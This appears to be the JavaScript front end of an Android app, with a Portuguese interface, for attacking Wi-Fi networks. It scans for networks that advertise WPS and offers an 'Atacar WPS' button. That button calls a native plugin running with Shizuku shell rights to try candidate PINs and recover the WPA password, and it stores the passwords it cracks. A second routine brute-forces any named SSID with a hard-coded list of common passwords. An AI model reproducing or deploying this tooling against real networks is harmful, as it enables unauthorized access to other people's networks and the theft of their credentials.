const $ = (id) => document.getElementById(id);
const WifiNative = window.Capacitor.Plugins.WifiNative;
const Shizuku = window.Capacitor.Plugins.Shizuku;
const Wps = window.Capacitor.Plugins.Wps;

const permBox = $('permBox'), netList = $('netList'), detail = $('detail');
const shizOut = $('shizOut'), wpsLog = $('wpsLog');

/* ---------- permissões ---------- */
async function askPerms(){
  if(!WifiNative){ alert('Plugin nativo não encontrado. Rode npx cap sync.'); return; }
  await WifiNative.requestPermissions();
  permBox.classList.add('hidden');
}
$('btnPerm').onclick = askPerms;

/* ---------- scan ---------- */
$('btnScan').onclick = async () => {
  if(!WifiNative){ alert('Plugin nativo ausente.'); return; }
  const ok = await WifiNative.hasPermissions();
  if(!ok){ permBox.classList.remove('hidden'); await askPerms(); }
  netList.innerHTML = '<p class="muted">Escaneando...</p>';
  try{
    const { networks } = await WifiNative.scan();
    if(!networks.length){ netList.innerHTML = '<p class="muted">Nenhuma rede. Ligue o WiFi e o GPS.</p>'; return; }
    renderNets(networks);
  }catch(e){ netList.innerHTML = `<p class="muted">Erro: ${e.message||e}</p>`; }
};

function renderNets(networks){
  netList.innerHTML = '';
  networks.sort((a,b)=>b.rssi-a.rssi).forEach(n=>{
    const wps = (n.capabilities||'').toUpperCase().includes('[WPS]');
    const d = document.createElement('div');
    d.className = 'net';
    d.innerHTML = `<div><b>${n.ssid||'&lt;oculta&gt;'}</b>
      <small>${wps?'<span style="color:#4ade80">[WPS]</span> · ':''}${(n.capabilities||'').includes('WPA')?'WPA':'Aberta'} · ${n.frequency}MHz</small></div>
      <span class="rssi">${n.rssi}dBm</span>`;
    d.onclick = ()=> showDetail(n);
    netList.appendChild(d);
  });
}

function showDetail(n){
  detail.className = '';
  detail.innerHTML = `<div class="mono">
SSID: ${n.ssid}<br>BSSID: ${n.bssid}<br>Segurança: ${n.capabilities}<br>Sinal: ${n.rssi} dBm<br>Freq: ${n.frequency} MHz</div>
<div id="pinBox" class="mono muted" style="margin-top:8px"></div>
<button id="btnAtk" class="btn-primary" style="margin-top:8px">Atacar WPS</button>`;
  $('inpSSID').value = n.ssid;
  $('btnAtk').onclick = ()=> attackWps(n);
  if(Wps && (n.capabilities||'').toUpperCase().includes('[WPS]')){
    Wps.candidates({ bssid: n.bssid, ssid: n.ssid }).then(r=>{
      $('pinBox').textContent = 'PINs que serão testados: ' + r.pins.join(', ');
    }).catch(()=>{});
  }
}

/* ---------- shizuku ---------- */
function say(s){ shizOut.textContent += s + '\n'; }

$('btnShizuku').onclick = async () => {
  if(!Shizuku) return say('plugin Shizuku ausente — reinstale o APK');
  const st = await Shizuku.status();
  if(!st.running) return say('Serviço do Shizuku morto. Abra o app Shizuku e toque em Começar.');
  if(st.granted) return say('Já autorizado.');
  say('Pedindo autorização...');
  try { await Shizuku.request(); say('Autorizado.'); }
  catch(e){ say('Negado: ' + (e.message||e)); }
};

$('btnProbe').onclick = async () => {
  if(!Shizuku) return say('plugin Shizuku ausente');
  try{
    const r = await Shizuku.probe();
    say(r.out || r.err);
    say(r.out.includes('uid=2000') ? '>>> OK: rodando como shell' : '>>> ATENÇÃO: não é uid=2000');
  }catch(e){ say('erro: ' + (e.message||e)); }
};

$('btnForget').onclick = async () => {
  if(!Wps) return say('plugin Wps ausente');
  try{
    const r = await Wps.forgetCurrent();
    say('Rede esquecida: ' + r.ssid);
  }catch(e){ say('erro: ' + (e.message||e)); }
};

$('btnScanWps').onclick = async () => {
  if(!Wps) return say('plugin Wps ausente');
  try{
    await Wps.requestScanPermission();
    const r = await Wps.scanWps();
    netList.innerHTML = '';
    if(!r.networks.length){
      netList.innerHTML = `<p class="muted">0 de ${r.total} redes com [WPS]. O bairro não tem WPS ou o scan está travado.</p>`;
      return;
    }
    renderNets(r.networks);
    say(`${r.networks.length} de ${r.total} redes com [WPS]`);
  }catch(e){ say('erro: ' + (e.message||e)); }
};

$('btnCancel').onclick = () => { if(Wps) Wps.cancel(); };

/* ---------- ataque ---------- */
async function attackWps(n){
  if(!Wps || !Shizuku) return alert('plugins nativos ausentes — reinstale o APK');
  const st = await Shizuku.status();
  if(!st.granted) return alert('Autorize o Shizuku primeiro.');

  wpsLog.textContent = '';
  wpsLog.textContent += `=== ${n.ssid} / ${n.bssid} ===\n`;
  detail.querySelector('#btnAtk')?.setAttribute('disabled','');

  try{
    const r = await Wps.attack({ bssid: n.bssid, ssid: n.ssid });
    wpsLog.textContent += `\n>>> SENHA: ${r.psk}\n>>> PIN: ${r.pin}\n`;
    const a = load(); a.push({ ssid: r.ssid, pass: r.psk }); save(a); renderSaved();
    $('inpSaveSSID').value = r.ssid; $('inpSavePass').value = r.psk;
  }catch(e){
    wpsLog.textContent += `\n>>> FALHOU: ${e.message||e}\n`;
  }
}

Wps?.addListener('log', (d)=>{ wpsLog.textContent += d.line + '\n'; wpsLog.scrollTop = wpsLog.scrollHeight; });

/* ---------- teste de senhas comuns ---------- */
const COMUNS = ['12345678','123456789','1234567890','senha123','admin123','00000000','11111111','87654321','abc12345','wifi1234','internet','12341234','10203040','qwerty123','brasil123'];
$('btnBrute').onclick = async () => {
  const ssid = $('inpSSID').value.trim();
  if(!ssid) return alert('Informe o SSID.');
  if(!WifiNative) return alert('Plugin nativo ausente.');
  const out = $('bruteOut');
  out.textContent = '';
  for(const senha of COMUNS){
    out.textContent += `testando ${senha} ...\n`;
    try{
      const r = await WifiNative.testPassword(ssid, senha);
      if(r.connected){ out.textContent += `\n>>> CONECTOU com "${senha}"`; return; }
    }catch(e){ out.textContent += `falhou ${senha}\n`; }
  }
  out.textContent += '\nNenhuma senha da lista funcionou.';
};

/* ---------- senhas salvas ---------- */
const KEY = 'wifilab_saved';
const load = ()=> JSON.parse(localStorage.getItem(KEY)||'[]');
const save = (a)=> localStorage.setItem(KEY, JSON.stringify(a));
function renderSaved(){
  const a = load(), box = $('savedList');
  box.innerHTML = a.length? '' : '<p class="muted">Nenhuma.</p>';
  a.forEach((it,i)=>{
    const d = document.createElement('div');
    d.className = 'net';
    d.innerHTML = `<div><b>${it.ssid}</b><small>${it.pass}</small></div>
      <button style="width:auto;padding:6px 10px;background:#26333d;color:#e6edf3">x</button>`;
    d.querySelector('button').onclick = ()=>{ const b = load(); b.splice(i,1); save(b); renderSaved(); };
    box.appendChild(d);
  });
}
$('btnSave').onclick = ()=>{
  const s = $('inpSaveSSID').value.trim(), p = $('inpSavePass').value.trim();
  if(!s||!p) return alert('Preencha SSID e senha.');
  const a = load(); a.push({ ssid:s, pass:p }); save(a);
  $('inpSaveSSID').value = ''; $('inpSavePass').value = ''; renderSaved();
};
renderSaved();

/* ---------- ferramentas ---------- */
$('btnGen').onclick = ()=>{
  const c = 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789!@#$%&*';
  let s = ''; for(let i=0;i<16;i++) s += c[Math.floor(Math.random()*c.length)];
  $('genOut').textContent = s;
};
$('btnQR').onclick = async ()=>{
  if(!WifiNative) return alert('Plugin nativo ausente.');
  const { ssid } = await WifiNative.currentWifi();
  const reg = load().find(x => x.ssid === ssid);
  const pass = reg ? reg.pass : '';
  const payload = `WIFI:T:WPA;S:${ssid};P:${pass};;`;
  const qr = await import('https://cdn.jsdelivr.net/npm/qrcode@1.5.3/build/qrcode.min.js');
  $('qrOut').innerHTML = '';
  const cv = document.createElement('canvas');
  await qr.toCanvas(cv, payload, { width: 240 });
  $('qrOut').appendChild(cv);
};
